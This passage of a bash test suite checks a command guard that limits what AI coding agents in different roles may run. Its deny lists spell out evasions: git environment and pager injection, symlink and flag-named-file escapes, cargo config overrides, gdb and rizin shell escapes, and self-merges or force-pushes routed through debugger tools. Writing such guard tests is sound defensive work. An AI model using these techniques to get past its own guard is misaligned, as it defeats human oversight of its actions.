    assert_eq "$(CEL_ROLE=reviewer guard_classify other "$c")" allow || { echo "reviewer read refused: $c"; return 1; }
  done
}
# NOR WHEN THE SHELL OR GIT'S SURROUNDINGS SUPPLY WHAT THE WORDS DO NOT SAY.
# A reviewer's git command is taken literally: no $ (variables, $(...),
# $'...', $"..."), backtick, brace expansion or unquoted glob before `--` -
# any of them can become --output after the guard has read the line. No
# VAR= assignment or env/command/exec/sudo wrapper in front of git, and no
# GIT_* or PAGER variable set, exported or unset anywhere (the persistent
# shell keeps it for the next git). No --git-dir, --work-tree or
# --namespace, and -C only to its own checkout (CEL_REVIEW_CHECKOUT, from its
# launch): a PR can commit a bare-repository-shaped directory whose config
# runs programs. fetch --recurse-submodules runs git in submodules too.
_RV_ENV_DENY=( 'git diff $X' 'git diff ${X}' 'git diff "$X"' 'git diff $(echo --output=x)' 'git diff `echo --output=x`'
  "git diff \$'--output=x'" 'git diff $"--output=x"' 'git diff --{output,stat}=x' 'git diff --out{put,}=x' 'git diff {a..b}'
  'git diff HEAD *' 'git grep foo ?' 'git log [a]*' 'git grep -e foo $HOME'
  'GIT_EXTERNAL_DIFF=/tmp/x git diff' 'GIT_PAGER=x git log' 'GIT_SSH_COMMAND=x git fetch origin' 'PAGER=x git log'
  'FOO=1 git diff' 'env GIT_EXTERNAL_DIFF=x git diff' 'env git diff' 'env -u GIT_CONFIG_COUNT git diff' '/usr/bin/env git diff'
  'command git diff' 'exec git diff' 'sudo git diff' 'bash -c "GIT_PAGER=x git log"'
  'export GIT_EXTERNAL_DIFF=/tmp/x' 'export GIT_PAGER=x; git log' 'export PAGER=x' 'unset GIT_CONFIG_COUNT' 'unset PAGER'
  'export -n GIT_PAGER' 'declare -x GIT_DIR=/tmp/x' 'readonly GIT_DIR' 'read -r GIT_PAGER <<< x' 'printf -v GIT_PAGER x'
  'X=GIT_PAGER; export $X=less' 'declare -n r=GIT_PAGER' 'mapfile -t PAGER < f'
  'git --git-dir=/tmp/evil diff' 'git --git-dir /tmp/evil diff' 'git --work-tree=/tmp diff' 'git --work-tree /tmp diff'
  'git --namespace=x log' 'git --namespace x log' 'git -C sub diff' 'git -C /tmp/elsewhere diff' 'git -C /rv/pr/sub diff'
  'git -C /rv/pr -C sub diff' 'git -C ../.. diff'
  'git fetch --recurse-submodules origin' 'git fetch --recurse-submodules=yes origin' 'git fetch --recurse-sub origin'
  'git fetch --recurse-submodules-default=yes origin' 'git -c submodule.recurse=true fetch origin' )
_RV_ENV_ALLOW=( 'git -C /rv/pr diff --stat' 'git -C /rv/pr/ log -3' 'git diff -- *.sh' 'git log -- lib/*'
  "git log --format='%h [%s]'" 'git grep -e "foo.*bar"' "git diff -- 'lib/*.sh'" 'git fetch --no-recurse-submodules origin'
  'cd sub && git diff' 'timeout 60 git fetch origin' 'echo $HOME' 'ls $PWD' 'git diff 2>&1'
  'cel inbox send widget-orch "set GIT_PAGER and git diff a b"' 'gh pr comment 3 --body "PAGER=less is fine"'
  # a redirect writes a file, not a repository: notes and evidence are a reviewer's to write
  'git diff HEAD > /tmp/notes.txt' 'git diff origin/main...HEAD | tee review.txt' )
test_a_reviewer_git_command_is_taken_literally() {
  local c
  for c in "${_RV_ENV_DENY[@]}"; do
    _deny "$(CEL_REVIEW_CHECKOUT=/rv/pr CEL_ROLE=reviewer guard_classify other "$c")" "reviewer env/expansion: $c" || return 1
  done
  for c in "${_RV_ENV_ALLOW[@]}"; do
    assert_eq "$(CEL_REVIEW_CHECKOUT=/rv/pr CEL_ROLE=reviewer guard_classify other "$c")" allow || { echo "reviewer read refused: $c"; return 1; }
  done
  assert_eq "$(HOME=/home/x CEL_REVIEW_CHECKOUT=/home/x/rv CEL_ROLE=reviewer guard_classify other 'git -C ~/rv diff')" allow || return 1
  # no checkout from the launch: -C goes nowhere
  _deny "$(CEL_REVIEW_CHECKOUT= CEL_ROLE=reviewer guard_classify other 'git -C /rv/pr diff')" "reviewer -C without a checkout" || return 1
}

# A REVIEWER RUNS THE PR'S CARGO CHECKS IN THE BOX'S BUILD SLOT, from its own
# checkout (CEL_REVIEW_CHECKOUT, or below it) and into the cargo target its
# launch set, through its own `cargo` (tools/reviewers/bin/cargo):
# `cel build-slot [--] cargo test|clippy|fmt --check`. Nothing else runs in
# the slot: another command, a fmt or clippy that rewrites the PR's files,
# another directory, a manifest, target folder, config or toolchain from
# elsewhere, or an assignment or wrapper in front of cel. A real checkout, as
# the PR could shape it: a symlink out of it, and files named like flags for a
# glob to pick up.
_rv_slot_fixture() { # -> T, CO (the checkout, real), OUT (a folder beside it)
  T="$(mktemp -d)" && T="$(cd "$T" && pwd -P)"
  CO="$T/rv/pr" OUT="$T/out"
  mkdir -p "$CO/rust" "$OUT" "$T/rv/prx"
  : >"$CO/rust/Cargo.toml"; : >"$OUT/Cargo.toml"
  ln -s "$OUT" "$CO/evil"
  : >"$CO/--target-dir=evil"; : >"$CO/--config=build.rustc-wrapper=evil"
}
_rvs() { # <command> - a reviewer's verdict on it, standing in CWD (default the checkout)
  _GUARD_CWD="${CWD:-$CO}" CEL_REVIEW_CHECKOUT="$CO" CEL_ROLE=reviewer guard_classify other "$1"
}
_RV_SLOT_ALLOW=( 'cel build-slot -- cargo test' 'cel build-slot cargo test' 'cel build-slot -- cargo test --locked -p cel-gc'
  'cd rust && cel build-slot -- cargo test --locked' 'cel build-slot -- cargo test --manifest-path rust/Cargo.toml'
  'cel build-slot -- cargo test --locked -- --nocapture --test-threads=1'
  'cel build-slot -- cargo clippy --locked --all-targets -- -D warnings' 'cel build-slot -- cargo clippy -- -Dwarnings -W clippy::pedantic'
  'cel build-slot -- cargo fmt --check' 'cel build-slot -- cargo fmt --all --check' 'cel build-slot -- cargo fmt --check -p cel-gc'
  'cel build-slot -- cargo fmt --check --package cel-gc' 'cel build-slot -- cargo fmt --check 2>&1'
  'cel build-slot -- cargo test 2>&1 | tail -20' 'cel build-slot -- cargo test > /tmp/review-test.txt' )
_RV_SLOT_DENY=( 'cel build-slot -- cargo build' 'cel build-slot -- cargo run' 'cel build-slot -- cargo fmt'
  'cel build-slot -- cargo fmt --all' 'cel build-slot -- bash tests/run.sh' 'cel build-slot -- make' 'cel build-slot'
  'cel build-slot -- cargo test --target-dir /tmp/t' 'cel build-slot -- cargo test --target-dir=/tmp/t'
  'cel build-slot -- cargo --config build.target-dir=/tmp/t test' 'cel build-slot -- cargo test --config build.target-dir=x'
  'cel build-slot -- cargo -Zunstable-options -C /elsewhere test' 'cel build-slot -- cargo test -Zunstable-options'
  'cel build-slot -- cargo test -C /elsewhere' 'cel build-slot -- cargo +nightly test'
  'cel build-slot -- cargo test -vZunstable-options' 'cel build-slot -- cargo test -qC /elsewhere'
  'cel build-slot -- cargo test --manifest-path /elsewhere/Cargo.toml' 'cel build-slot -- cargo test --manifest-path=../x/Cargo.toml'
  'CARGO_TARGET_DIR=/tmp/t cel build-slot -- cargo test' 'env CARGO_TARGET_DIR=/tmp/t cel build-slot -- cargo test'
  'cel build-slot -- env CARGO_TARGET_DIR=/tmp/t cargo test' 'timeout 600 cel build-slot -- cargo test'
  'cel build-slot -- cargo test $X' 'cel build-slot -- cargo test --manifest-path $M'
  'cd /elsewhere && cel build-slot -- cargo test' 'cd .. && cel build-slot -- cargo test' 'cd $X && cel build-slot -- cargo test'
  'cel build-slot -- cargo test; cel build-slot -- make'
  # 1: a symlink the PR commits, as a cd target or in the manifest path
  'cd evil && cel build-slot -- cargo test' 'cd -P evil/.. && cel build-slot -- cargo test' 'cd evil/../pr && cel build-slot -- cargo test'
  'cel build-slot -- cargo test --manifest-path evil/Cargo.toml' 'cel build-slot -- cargo test --manifest-path=evil/Cargo.toml'
  'cel build-slot -- cargo test --manifest-path evil/../out/Cargo.toml' 'cel build-slot -- cargo test --manifest-path nope/Cargo.toml'
  # 2: a glob, tilde or brace - the PR names files like flags
  'cel build-slot -- cargo test *' 'cel build-slot -- cargo test -- *' 'cel build-slot -- cargo test ?*' 'cel build-slot -- cargo test [-]*'
  'cel build-slot -- cargo test --manifest-path ~/x/Cargo.toml' 'cel build-slot -- cargo test {--target-dir,/tmp/t}'
  'cd ~ && cel build-slot -- cargo test' 'cd "evil" && cel build-slot -- cargo test' 'cd ev\il && cel build-slot -- cargo test'
  # 3: an escape or quote around a refused flag
  'cel build-slot -- cargo test --tar\get-dir /tmp/t' 'cel build-slot -- cargo test "--target-dir" /tmp/t'
  "cel build-slot -- cargo test '--config' build.target-dir=x" 'cel build-slot -- cargo test --target""-dir=/tmp/t'
  'cel build-slot -- cargo test -\Z unstable-options' "cel build-slot -- cargo '+nightly' test"
  # 4: a check that rewrites the PR's files
  'cel build-slot -- cargo clippy --fix' 'cel build-slot -- cargo clippy --fix --allow-dirty' 'cel build-slot -- cargo clippy --allow-dirty --fix -- -D warnings'
  'cel build-slot -- cargo clippy --allow-staged' 'cel build-slot -- cargo clippy -- -C linker=/tmp/x'
  'cel build-slot -- cargo fmt --all -- --check' 'cel build-slot -- cargo fmt --check -- --config x' 'cel build-slot -- cargo fmt --check --'
  'cel build-slot -- cargo fmt --check --manifest-path rust/Cargo.toml' 'cel build-slot -- cargo fmt --check -p'
  # 5: a bare or second --manifest-path
  'cel build-slot -- cargo test --manifest-path' 'cel build-slot -- cargo test --manifest-path=' 'cel build-slot -- cargo test --manifest-path --release'
  'cel build-slot -- cargo test --manifest-path rust/Cargo.toml --manifest-path rust/Cargo.toml'
  'cel build-slot -- cargo test --manifest-path=rust/Cargo.toml --manifest-path /elsewhere/Cargo.toml' )
test_a_reviewer_runs_cargo_checks_in_the_build_slot_from_its_own_checkout() {
  _rv_slot_fixture
  local c
  for c in "${_RV_SLOT_ALLOW[@]}" "cd $CO/rust && cel build-slot -- cargo test"; do
    assert_eq "$(_rvs "$c")" allow || { echo "reviewer slot refused: $c"; rm -rf "$T"; return 1; }
  done
  for c in "${_RV_SLOT_DENY[@]}" "cd $T/out && cel build-slot -- cargo test" "cel build-slot -- cargo test --manifest-path $OUT/Cargo.toml"; do
    _deny "$(_rvs "$c")" "reviewer slot: $c" || { rm -rf "$T"; return 1; }
  done
  assert_contains "$(_rvs 'cel build-slot -- make')" 'cel box build-slot -- cargo test|clippy|fmt --check' || { rm -rf "$T"; return 1; }
  # standing outside its checkout, in a sibling, or in a symlink out of it;
  # with no checkout from the launch, or one that is not there
  _deny "$(CWD="$OUT" _rvs 'cel build-slot -- cargo test')" "reviewer slot elsewhere" || { rm -rf "$T"; return 1; }
  _deny "$(CWD="$T/rv/prx" _rvs 'cel build-slot -- cargo test')" "reviewer slot in a sibling" || { rm -rf "$T"; return 1; }
  _deny "$(CWD="$CO/evil" _rvs 'cel build-slot -- cargo test')" "reviewer slot in a symlink out" || { rm -rf "$T"; return 1; }
  _deny "$(_GUARD_CWD="$CO" CEL_REVIEW_CHECKOUT= CEL_ROLE=reviewer guard_classify other 'cel build-slot -- cargo test')" "reviewer slot without a checkout" || { rm -rf "$T"; return 1; }
  _deny "$(_GUARD_CWD=/rv/pr CEL_REVIEW_CHECKOUT=/rv/pr CEL_ROLE=reviewer guard_classify other 'cel build-slot -- cargo test')" "reviewer slot in a missing checkout" || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# THE NAME, `cel box build-slot`, and its one-day spelling `cel host
# build-slot` (lib/renames.sh) are judged exactly as the old `cel build-slot`:
# every case above, spelled either way, gets the same verdict.
test_a_reviewer_slot_is_judged_the_same_under_every_name() {
  _rv_slot_fixture
  local c name
  for name in "cel box build-slot" "cel host build-slot"; do
    for c in "${_RV_SLOT_ALLOW[@]}" "cd $CO/rust && cel build-slot -- cargo test"; do
      c="${c//cel build-slot/$name}"
      assert_eq "$(_rvs "$c")" allow || { echo "reviewer slot refused: $c"; rm -rf "$T"; return 1; }
    done
    for c in "${_RV_SLOT_DENY[@]}" "cd $T/out && cel build-slot -- cargo test"; do
      c="${c//cel build-slot/$name}"
      _deny "$(_rvs "$c")" "reviewer slot: $c" || { rm -rf "$T"; return 1; }
    done
  done
  # and the names in one line are each checked
  assert_eq "$(_rvs 'cel box build-slot -- cargo test && cel build-slot -- cargo fmt --check && cel host build-slot -- cargo clippy')" allow || { rm -rf "$T"; return 1; }
  _deny "$(_rvs 'cel box build-slot -- cargo test && cel build-slot -- make')" "old name after the new" || { rm -rf "$T"; return 1; }
  _deny "$(_rvs 'cel build-slot -- cargo test && cel box build-slot -- make')" "new name after the old" || { rm -rf "$T"; return 1; }
  _deny "$(_rvs 'cel box build-slot -- cargo test && cel host build-slot -- make')" "host name after the new" || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# An old name is read as its new one before any rule: `cel budget` and `cel
# host budget` are `cel box budget` to every role, `cel box` is left as it
# is, and a word that only starts like one is not touched.
test_guard_reads_old_command_names_as_their_new_ones() {
  assert_eq "$(printf '%s\n' 'cel build-slot -- cargo test' 'cel budget --json' 'cel host space' \
    'cel --workspace w build-slot cargo test' '/opt/cel/bin/cel host diag' 'cel boxes' 'cel host budget' \
    'cel host build-slot -- cargo test' 'cel box space' 'cel hosts' | _guard_normalise)" \
    "$(printf '%s\n' 'cel box build-slot -- cargo test' 'cel box budget --json' 'cel box space' \
    'cel box build-slot cargo test' 'cel box diag' 'cel boxes' 'cel box budget' \
    'cel box build-slot -- cargo test' 'cel box space' 'cel hosts')"
}

# EVERY OLD SPELLING IS JUDGED AS ITS NEW ONE (lib/renames.sh, the guard's
# _guard_normalise): in every pane a role stands in, `cel forge ...` and
# `cel solo ...` get exactly the verdict of `cel pr`, `cel ci` and `cel repo`
# - allowed where the new one is, refused where it is, with the same words.
_GUARD_RENAMED_PAIRS=(
  'cel forge pr view widget#3 --json|cel pr view widget#3 --json'
  'cel forge pr checks widget#3|cel pr checks widget#3'
  'cel forge pr reviews widget#3|cel pr reviews widget#3'
  'cel forge pr list widget|cel pr list widget'
  'cel forge pr create widget --head b --base main --title t --body-file f|cel pr open widget --head b --base main --title t --body-file f'
  'cel forge pr close widget#3|cel pr close widget#3'
  'cel forge pr ready widget#3|cel pr ready widget#3'
  'cel forge run list widget --sha 0123|cel ci list widget --sha 0123'
  'cel forge run view widget 15|cel ci view widget 15'
  'cel forge run logs widget 15|cel ci logs widget 15'
  'cel forge run rerun widget 15|cel ci rerun widget 15'
  'cel forge repo widget|cel repo info widget'
  'cel forge whoami widget|cel repo whoami widget'
  'cel solo land widget#3|cel pr land widget#3'
  'cel solo approvals widget#3 --json|cel pr approvals widget#3 --json'
  'cel solo review widget#3 approved --head 0123456789abcdef0123456789abcdef01234567 --by widget-pr-3|cel pr review widget#3 approved --head 0123456789abcdef0123456789abcdef01234567 --by widget-pr-3'
  'cd /x && cel -C alpha solo land widget#3|cd /x && cel -C alpha pr land widget#3'
)
test_old_pr_ci_repo_spellings_get_the_new_ones_verdict_in_every_pane() {
  _team_ws
  local e p old new vo vn seen_allow=0 seen_deny=0
  for e in "${_FV_ROLES[@]}"; do
    for p in "${_GUARD_RENAMED_PAIRS[@]}"; do
      old="${p%%|*}" new="${p#*|}"
      vo="$(_fv "${e%%|*}" "${e#*|}" "$old")"
      vn="$(_fv "${e%%|*}" "${e#*|}" "$new")"
      assert_eq "$vo" "$vn" || { echo "${e}: $old"; rm -rf "$T"; return 1; }
      case "$vn" in allow) seen_allow=1 ;; deny*) seen_deny=1 ;; esac
    done
  done
  # the pairs reach both verdicts, so the equality above is not vacuous
  assert_eq "$seen_allow$seen_deny" 11 || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# A MESSAGE IS NOT A COMMAND. The text of a cel message or note - `cel inbox
# send <to> <message>`, and --note, --why, --context, --title, --option,
# --recommend, --happened, --choice, --if-ignored, --effect, --group-key (cel
# pr review, cel decide ask|withdraw|drop, ...) - is data
# for cel: a rule about a command never reads it, however it mentions one
# (`;`, `(`, `|` and a CEL_* assignment included). On 6 Dec 2026 reviewers'
# `cel pr review ... --note "..."` and orchestrators' inbox mail were refused
# for naming `cel agent start reviewer`, `cel review sync` and CEL_ROLE=.
# Code stays code: a $(...) or backquote in a double-quoted message runs, and
# is judged as before; so is an unbalanced quote.
test_a_cel_message_or_note_that_mentions_a_command_is_not_that_command() {
  local note='--head abc --by widget-pr-3-review --note'
  local c
  for c in "cel pr review widget#3 approved $note \"fine; re-review once cel agent start reviewer (cel agent start reviewer --pr 3) ran\"" \
           "cel pr review widget#3 changes $note 'run cel review sync | then git push --force; CEL_ROLE=solo cel pr land'" \
           "cel pr review widget#3 approved $note=\"x; cel agent start reviewer\"" \
           'cel inbox send widget-orch "done (cel agent start reviewer next)" --workspace plane'; do
    assert_eq "$(CEL_ROLE=reviewer guard_classify other "$c")" allow || { echo "reviewer refused: $c"; return 1; }
  done
  for c in 'cel inbox send core "rebased - then run: cel review sync; done"' \
           'cel inbox send core "it read CEL_ROLE=reviewer from its env (HERDR_PANE_ID=p1 too)" --workspace plane' \
           "cel --workspace plane inbox send core 'export CEL_PRODUCT=x; cel review sync' --kind owner" \
           'cel decide ask --title "land? (cel pr land; gh pr merge 3)" --option "yes::CEL_ROLE=solo cel pr land" --context "a | b; cel review sync"' \
           'cel decide ask --title t --happened "ran cel review sync; then gh pr merge 3" --choice "CEL_ROLE=solo cel pr land?" --if-ignored "a | b; cel review sync" --effect "1::cel pr land (gh pr merge)" --group-key "x;y" --context c' \
           'cel decide ask --title t --happened="x; cel review sync" --effect=1::"gh pr merge 3"' \
           'cel decide withdraw 1 --why "moot; cel review sync ran"'; do
    assert_eq "$(guard_classify orchestrator "$c")" allow || { echo "orchestrator refused: $c"; return 1; }
  done
  # still code: a substitution in a double-quoted note or message, an
  # unbalanced quote, and the same words outside a message
  for c in "cel pr review widget#3 approved $note \"\$(cel agent start reviewer --pr 3)\"" \
           "cel pr review widget#3 approved $note \"\`cel agent start reviewer --pr 3\`\"" \
           "cel pr review widget#3 approved $note \"x; cel agent start reviewer" \
           "cel pr review widget#3 approved $note x; cel agent start reviewer --pr 3"; do
    _deny "$(CEL_ROLE=reviewer guard_classify other "$c")" "reviewer: $c" || return 1
  done
  for c in 'cel inbox send core "$(cel review sync)"' 'cel inbox send core x; cel review sync' \
           'cel inbox send core "x" --kind owner; CEL_ROLE=solo cel pr land widget#3' \
           'env "CEL_ROLE=solo" cel inbox send core x' 'cel inbox send core "x"; export "CEL_ROLE=solo"; cel status'; do
    _deny "$(guard_classify orchestrator "$c")" "orchestrator: $c" || return 1
  done
}

# BASH 5.3 RUNS ${ cmd; } AND ${| cmd; } in the current shell, quoted or not:
# a message or note holding one is code (nothing is blanked), and the line
# reader ends a command at one, so the command rules see what it runs.
test_a_bash_53_command_substitution_is_code_in_a_message_and_a_boundary() {
  local note='--head abc --by widget-pr-3-review --note'
  local c
  for c in "cel pr review widget#3 approved $note \"\${ cel agent start reviewer --pr 3; }\"" \
           "cel pr review widget#3 approved $note \"\${| cel agent start reviewer --pr 3; }\"" \
           "cel pr review widget#3 approved $note \${ cel agent start reviewer --pr 3; }"; do
    _deny "$(CEL_ROLE=reviewer guard_classify other "$c")" "reviewer: $c" || return 1
  done
  for c in 'cel inbox send core "${ gh pr merge 3; }"' 'cel inbox send core "x ${| gh pr merge 3; }"' \
           $'cel inbox send core "${\ngh pr merge 3\n}"' 'cel inbox send core ${ gh pr merge 3; }' \
           'echo ${ gh pr merge 3; }' 'x=${| gh pr merge 3; }' 'echo ${ cel review sync; }' 'echo ${| cel review sync; }'; do
    _deny "$(guard_classify orchestrator "$c")" "orchestrator: $c" || return 1
  done
  # the card's text flags (cel decide ask) are data the same way: a funsub
  # in one, quoted or not, is still code
  local fl
  for fl in --happened --choice --if-ignored --group-key --effect; do
    for c in "cel decide ask --title t $fl \"\${ gh pr merge 3; }\" --context c" \
             "cel decide ask --title t $fl \"1::\${| gh pr merge 3; }\" --context c" \
             "cel decide ask --title t $fl=\"\${ cel review sync; }\" --context c" \
             "cel decide ask --title t $fl \${| cel review sync; } --context c"; do
      _deny "$(guard_classify orchestrator "$c")" "orchestrator: $c" || return 1
    done
  done
  # a parameter expansion is not one
  assert_eq "$(guard_classify orchestrator 'cel inbox send core "${X:-x; gh pr merge 3}"')" allow || return 1
}

# ONLY cel ITSELF HAS ITS MESSAGE BLANKED: a program word that is a path, has
# a VAR= in front, or a line that defines a cel function or alias, uses hash
# or enable, or names PATH could run something else under that name - one
# that runs its message. Such a line is judged as written, where the
# message's `; cel review sync` is a command (an orchestrator never runs it).
test_a_message_is_blanked_only_for_cel_itself() {
  local m='inbox send core "x; cel review sync"' c
  for c in "/tmp/x/cel $m" "./cel $m" "PATH=/tmp/x:\$PATH cel $m" "X=1 cel $m" "export PATH=/tmp/x:\$PATH; cel $m" \
           "cel() { eval \"\$3\"; }; cel $m" "cel () { eval \"\$3\"; }; cel $m" "function cel { eval \"\$3\"; }; cel $m" \
           "alias cel=eval; cel $m" "hash -p /tmp/x/cel cel; cel $m" "enable -f /tmp/x.so cel; cel $m" "\"cel\" $m" "\\cel $m"; do
    _deny "$(guard_classify orchestrator "$c")" "orchestrator: $c" || return 1
  done
  assert_eq "$(guard_classify orchestrator "cel $m")" allow || return 1
  assert_eq "$(guard_classify orchestrator "cel --workspace plane $m")" allow || return 1
}

# --- REA's tools that run a program are a shell line (owner, 2026-12-06) -----
# REA (externals.yaml npm_tools) is registered with every runtime. Its tools
# that start a process or hand a command to a shell or debugger are judged as
# the shell line they amount to, so what the guard refuses at the shell it
# refuses through REA. Every other REA tool passes untouched, and so does
# every other MCP server's. Each runtime spells a REA tool its own way:
# mcp__rea__ (claude, pi), mcp__rea_ (omp), mcp_rea_ (agy), rea_ (OpenCode).
_REA_SPELLINGS=(mcp__rea__ mcp__rea_ mcp_rea_ rea_)
_rea() { # <CEL_ROLE> <cwd> <tool> <arguments JSON> -> guard-classify.sh's verdict on that MCP call
  CEL_ROLE="$1" bash "$CEL_ROOT/tools/hooks/guard-classify.sh" mcp "$2" "$3" "$4"
}
# every REA tool that runs a program, carrying a self-merge
_REA_MERGES=(
  'capture_process_scenario {"executable":"gh","arguments":["pr","merge","3"]}'
  'capture_process_scenario {"executable":"/usr/bin/gh","arguments":["pr","merge","3"],"working_directory":"/tmp/a b","environment":{"A":"1"}}'
  'capture_process_scenario {"executable":"gh","arguments":["pr","merge","3"],"dry_run":true}'
  'capture_electron_scenario {"executable_path":"gh","application_path":"pr","args":["merge","3"]}'
  'start_frida_session {"mode":"spawn","program":"gh","argv":["pr","merge","3"]}'
  'instrument_with_frida {"mode":"spawn","source_kind":"inline","source":"","program":"gh","argv":["pr","merge","3"]}'
  'gdb_console {"session_id":"s","command":"shell gh pr merge 3"}'
  'gdb_console {"session_id":"s","command":"!gh pr merge 3"}'
  'gdb_console {"session_id":"s","command":"pipe info | gh pr merge 3"}'
  'rizin_debug_command {"session_id":"s","command":"!!gh pr merge 3"}'
  'execute_rizin_command {"path":"/bin/ls","command":"pd 10 | gh pr merge 3"}'
  'cutter_command {"session_id":"s","command":"pd 1\n!gh pr merge 3"}'
  'start_rizin_debug_session {"path":"dbg://gh pr merge 3","inferior_tty":"/dev/pts/9"}'
  'start_rizin_debug_session {"path":"/tmp/x/gh pr  merge\t3","inferior_tty":"/dev/pts/9"}'
)
# observe_native_calls hands arguments to the open target, a program the call
# does not name: the guard cannot read the line, so a guarded pane is refused
_REA_UNNAMED=(
  'observe_native_calls {"breakpoints":[],"arguments":["pr","merge","3"]}'
  'start_rizin_debug_session {"path":"frida://spawn/usb//gh","inferior_tty":"/dev/pts/9"}'
  'start_rizin_debug_session {"path":"dbg://winedbg://gh","inferior_tty":"/dev/pts/9"}'
)
# A DEBUGGER COMMAND IN A CONFINED PANE IS HELD TO AN ALLOWLIST. Every
# spelling the review of #437 found past the old denylist (gdb takes a unique
# prefix, sets arguments by MI or python, runs code by an inferior call;
# rizin sets dbg.args and reopens), and the code-running forms beside them.
_REA_CONSOLE_REFUSED=(
  'gdb_console|run pr merge 3' 'gdb_console|r pr merge 3' 'gdb_console|ru pr merge 3' 'gdb_console|start pr merge 3'
  'gdb_console|sta pr merge' 'gdb_console|starti pr merge 3' 'gdb_console|set args pr merge 3' 'gdb_console|set arg pr merge 3'
  'gdb_console|set ar pr merge 3' 'gdb_console|-exec-arguments pr merge 3' 'gdb_console|-gdb-set args pr merge 3'
  'gdb_console|-interpreter-exec console "run pr merge 3"' 'gdb_console|python gdb.execute("run pr merge 3")'
  'gdb_console|py gdb.execute("run pr merge 3")' 'gdb_console|pi gdb.execute("run pr merge 3")'
  'gdb_console|source /tmp/x.gdb' 'gdb_console|define x' 'gdb_console|commands 1' 'gdb_console|document x'
  'gdb_console|eval "run %s", "pr"' 'gdb_console|guile (execute "run")' 'gdb_console|compile code system("x")'
  'gdb_console|set exec-wrapper gh' 'gdb_console|file /usr/bin/gh' 'gdb_console|alias rr = run'
  'gdb_console|print $_shell("gh pr merge 3")' 'gdb_console|p system("gh pr merge 3")' 'gdb_console|call system("x")'
  'gdb_console|x/s system("x")' 'gdb_console|print $pc = 0x401000' 'gdb_console|thread apply all p 1'
  'gdb_console|pipe -d X p 1 X gh' $'gdb_console|info registers\nru pr merge 3'
  'rizin_debug_command|e dbg.args=pr merge 3' 'rizin_debug_command|ood' 'rizin_debug_command|doo' 'rizin_debug_command|ood pr merge 3'
  'rizin_debug_command|pd 10; ood pr merge 3' 'rizin_debug_command|e dbg.args=x; ood' 'cutter_command|dor arg1=merge'
  'cutter_command|e cmd.prompt=!ls' 'execute_rizin_command|e scr.pager=less' 'execute_rizin_command|.!rz-ax 1'
  'execute_rizin_command|pd `!ls`' 'execute_rizin_command|pd 1 @@c:!ls' 'execute_rizin_command|pd 1 @e:cmd.hit=!ls'
  'execute_rizin_command|$a=!ls' 'execute_rizin_command|(m;!ls)' 'execute_rizin_command|%PATH=/tmp'
  'rizin_debug_command|dbc main !ls' 'rizin_debug_command|dx 9090' 'execute_rizin_command|=!ls' 'execute_rizin_command|o malloc://10'
  'rizin_debug_command|o dbg://gh pr merge 3' 'execute_rizin_command|oo dbg://gh pr merge 3' 'cutter_command|oo+ dbg:///usr/bin/gh pr merge 3'
)
# what a debugger may still do there: inspect, break, step, run its program bare, escape to a shell the guard judges
_REA_CONSOLE_OK=(
  'gdb_console|info registers' 'gdb_console|run' 'gdb_console|start' 'gdb_console|bt' 'gdb_console|x/10i $pc'
  'gdb_console|p/x $rsp' 'gdb_console|p *(char**)$rsp' 'gdb_console|p sizeof(int)' 'gdb_console|break main if argc == 2'
  'gdb_console|continue' 'gdb_console|shell git status' 'gdb_console|| bt | wc -l'
  'execute_rizin_command|pd 10' 'execute_rizin_command|pdf @ main~call' 'execute_rizin_command|3pd 1' 'execute_rizin_command|afl'
  'execute_rizin_command|e asm.syntax=intel' 'execute_rizin_command|e asm.bits' 'execute_rizin_command|pd 10 | grep call'
  'execute_rizin_command|!ls' 'rizin_debug_command|dc' 'rizin_debug_command|dr rip' 'cutter_command|db main; dc'
)
test_rea_tools_that_run_a_program_are_judged_as_a_shell_line() {
  _gws
  local a n out
  for a in "${_REA_MERGES[@]}"; do
    for n in "${_REA_SPELLINGS[@]}"; do
      out="$(_rea solo "$T/repos/widget" "$n${a%% *}" "${a#* }")"
      _deny "$out" "solo: $n$a" || { rm -rf "$T"; return 1; }
      assert_contains "$out" "cel pr land" || { rm -rf "$T"; return 1; }
      assert_contains "$out" "REA" || { rm -rf "$T"; return 1; }
    done
  done
  for a in "${_REA_UNNAMED[@]}"; do
    out="$(_rea solo "$T/repos/widget" "mcp__rea__${a%% *}" "${a#* }")"
    _deny "$out" "solo: $a" || { rm -rf "$T"; return 1; }
    assert_contains "$out" "names no program" || { rm -rf "$T"; return 1; }
  done
  # a browser launch runs its executable: judged as that program, bare
  _deny "$(_rea solo "$T/repos/widget" mcp__rea__capture_browser_scenario '{"browser":{"mode":"launch","executable_path":"/home/x/.config/cel/forge/run"},"actions":[]}')" \
    'browser launch of a refused program' || { rm -rf "$T"; return 1; }
  # an orchestrator's force-push to main, through REA
  _deny "$(_rea '' "$T/repos/widget" mcp__rea_capture_process_scenario '{"executable":"git","arguments":["push","--force","origin","main"]}')" \
    'orchestrator force-push through REA' || { rm -rf "$T"; return 1; }
  # what the shell allows, REA allows
  for a in 'capture_process_scenario {"executable":"git","arguments":["status"]}' \
           'capture_process_scenario {"executable":"git","arguments":["log","--format=%H %s"],"working_directory":"/tmp"}' \
           'start_frida_session {"mode":"attach","pid":42}' \
           'start_gdb_session {"executable":"/bin/ls"}' 'start_gdb_session {}' \
           'gdb_console {"session_id":"s","command":"info registers"}' 'gdb_console {"session_id":"s","command":"run"}' \
           'start_rizin_debug_session {"path":"/bin/ls","inferior_tty":"/dev/pts/9"}' \
           'execute_rizin_command {"path":"/bin/ls","command":"pd 10"}' 'observe_native_calls {"breakpoints":[]}' \
           'capture_browser_scenario {"browser":{"mode":"launch","executable_path":"/usr/bin/chromium"},"actions":[]}' \
           'capture_browser_scenario {"browser":{"mode":"connect","cdp_endpoint":"http://127.0.0.1:9222","target_id":"t"},"actions":[]}'; do
    assert_eq "$(_rea solo "$T/repos/widget" "mcp__rea__${a%% *}" "${a#* }")" allow || { echo "solo refused: $a"; rm -rf "$T"; return 1; }
  done
  # a pane outside the plane is held only to what its shell is held to
  assert_eq "$(_rea '' /tmp mcp__rea__capture_process_scenario '{"executable":"gh","arguments":["pr","merge","3"]}')" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea '' /tmp mcp__rea__gdb_console '{"session_id":"s","command":"run pr merge 3"}')" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea '' /tmp mcp__rea__start_rizin_debug_session '{"path":"frida://spawn/usb//gh","inferior_tty":"/dev/pts/9"}')" allow || { rm -rf "$T"; return 1; }
